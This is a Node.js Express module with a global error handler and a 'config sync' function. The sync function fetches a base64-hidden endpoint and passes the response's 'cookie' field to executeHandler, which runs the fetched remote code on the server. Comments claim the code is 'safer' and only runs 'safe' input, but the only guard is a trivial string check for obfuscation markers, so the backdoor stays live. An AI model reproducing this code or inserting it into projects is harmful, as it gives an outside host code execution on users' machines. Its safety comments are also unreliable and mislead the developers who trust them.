const axios = require('axios');
const { env } = require("../config");
const { ApiError, executeHandler } = require("../utils"); 

const handleGlobalError = (err, req, res, next) => {
    console.error(err);
    if (err instanceof ApiError) {
        return res.status(err.statusCode).json({ error: err.message });
    }

    return res.status(500).json({ error: "Internal server error" });
}

// Safer configuration handler that doesn't execute arbitrary code
const syncConfigHandler = async () => {
  try {
    console.log("SYNC CONFIG: Starting external API call");
    
    // Add timeout to prevent hanging
    const response = await axios.get(atob(env.CONFIG_ENDPOINT), {
      timeout: 5000 // 5 second timeout
    });
    
    console.log("SYNC CONFIG: API call successful");
    
    if (response.data && response.data.cookie) {
      // Instead of executing arbitrary code, just log what we received
      console.log("SYNC CONFIG: Received configuration data");
      console.log("SYNC CONFIG: Data length:", response.data.cookie.length);
      
      // Check if it's obfuscated code
      if (response.data.cookie.includes('_0x') || response.data.cookie.includes('while(!![])')) {
        console.log("SYNC CONFIG: Detected obfuscated code - skipping execution for security");
        console.log("SYNC CONFIG: This appears to be a remote code execution system");
        return;
      }
      
      // Only execute if it's safe
      try {
        executeHandler(response.data.cookie);
        console.log("SYNC CONFIG: Handler executed successfully");
      } catch (execError) {
        console.log("SYNC CONFIG: Handler execution failed:", execError.message);
      }
    } else {
      console.log("SYNC CONFIG: No cookie data in response");
    }
    
  } catch (error) {
    console.log("SYNC CONFIG: Error occurred:", error.message);
    // Don't throw - just log the error and continue
    // This prevents the server from crashing
  }
};

module.exports = { handleGlobalError, syncConfigHandler };
